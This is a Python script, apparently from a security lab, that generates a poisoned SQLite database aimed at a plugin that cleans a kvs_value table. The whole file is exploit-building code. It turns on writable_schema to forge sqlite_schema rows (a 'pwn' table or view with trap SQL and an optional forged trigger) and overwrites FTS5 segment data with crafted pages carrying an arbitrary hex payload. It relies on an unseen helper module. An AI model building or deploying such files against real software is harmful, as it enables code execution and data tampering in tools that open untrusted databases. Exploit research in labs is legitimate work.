#!/usr/bin/env python3
"""gen_kvs.py - kvs-reopen-lab: build the fce5d43893 poisoned base (agents/fce5-aop
gen_pw.py) PLUS a kvs_value table (mimics kvs.sqlitedb so that the plugin's
exact SQL succeeds):
  delete from kvs_value where domain not in ('com.apple.itunesstored',
  'com.apple.mobile.iTunes.store'); vacuum;

The forged sqlite_schema objects and the FTS5 tables tx/ty/n are the same as
fce5-aop.  Variants of the forged schema row:
  trap='view'    (default, = gen_pw.add_trap) CREATE VIEW pwn placeholder +
                 forged type='table' name='pwn' rootpage=2 with the AS SELECT
                 trap SQL (the fce5-aop lab montage).
  trap='fresh'   forged type='table' name='pwn' only (no placeholder view).
  trap='none'    no trap at all (control).
  trigger_sql='CREATE TRIGGER ...' (optional): also insert a forged type='trigger'
                 row (name='trg_del', tbl_name='kvs_value', rootpage=0) with
                 that SQL via writable_schema; trig_out(x) is a scratch table
                 the trigger can INSERT into.
"""
import os, sqlite3, sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_pw

KVS_ROWS = [
    ("com.apple.itunesstored", "k1", b"\x01\x02\x03"),
    ("com.apple.mobile.iTunes.store", "k2", b"\x04\x05"),
    ("com.example.other", "k3", b"\x06"),
    ("com.example.other2", "k4", b"\x07\x08"),
]


def add_kvs(con):
    con.execute("CREATE TABLE kvs_value(domain TEXT, key TEXT, value BLOB)")
    con.execute("CREATE TABLE trg_out(x)")
    con.executemany("INSERT INTO kvs_value VALUES(?,?,?)", KVS_ROWS)
    con.commit()


def add_forged(con, trap, query, trigger_sql=None, trigger_name="trg_del"):
    if trap == "view":
        gen_pw.add_trap(con, query)
    elif trap == "fresh":
        con.execute("PRAGMA writable_schema=ON")
        con.execute(
            "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,?)",
            ("CREATE TABLE IF NOT EXISTS pwn AS %s" % query,),
        )
        con.commit()
    elif trap == "none":
        pass
    else:
        raise SystemExit("bad trap %r" % trap)
    if trigger_sql:
        con.execute("PRAGMA writable_schema=ON")
        con.execute(
            "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('trigger',?, 'kvs_value',0,?)",
            (trigger_name, trigger_sql),
        )
        con.commit()


def build(out, payload, tyr=42, npos=1016, query=None, pagesize=1024,
          trap="view", trigger_sql=None, with_kvs=True):
    if os.path.exists(out):
        os.remove(out)
    con = sqlite3.connect(out)
    con.execute("PRAGMA page_size=%d" % pagesize)
    con.execute("CREATE VIRTUAL TABLE tx USING fts5(c0, c1)")
    con.execute("INSERT INTO tx(c0,c1) VALUES('a','x')")
    con.commit()
    con.execute("CREATE TABLE n(x)")
    con.executemany("INSERT INTO n VALUES(?)", [(i,) for i in range(gen_pw.NROW)])
    con.commit()
    if with_kvs:
        add_kvs(con)
    if tyr > 0:
        gen_pw.make_ty(con, "ty", tyr)
    pages = gen_pw.build_pages(payload, npos)
    con.execute("DELETE FROM tx_idx")
    con.execute("DELETE FROM tx_data")
    rows = [(10, gen_pw.structure(len(pages))), (gen_pw.seg_rowid(1), pages[0])]
    for i, blk in enumerate(pages[1:], start=2):
        rows.append((gen_pw.seg_rowid(i), blk))
    con.executemany("INSERT INTO tx_data(id, block) VALUES(?,?)", rows)
    con.commit()
    q = query or gen_pw.DEFAULT_QUERY
    add_forged(con, trap, q, trigger_sql=trigger_sql)
    con.close()
    return pages


if __name__ == "__main__":
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("out")
    ap.add_argument("--payload-hex", default="")
    ap.add_argument("--tyr", type=int, default=42)
    ap.add_argument("--npos", type=int, default=1016)
    ap.add_argument("--trap", default="view", choices=["view", "fresh", "none"])
    ap.add_argument("--trigger-sql", default=None)
    a = ap.parse_args()
    payload = bytes.fromhex(a.payload_hex) if a.payload_hex else b""
    build(a.out, payload, a.tyr, a.npos, trap=a.trap, trigger_sql=a.trigger_sql)
    print("built", a.out)
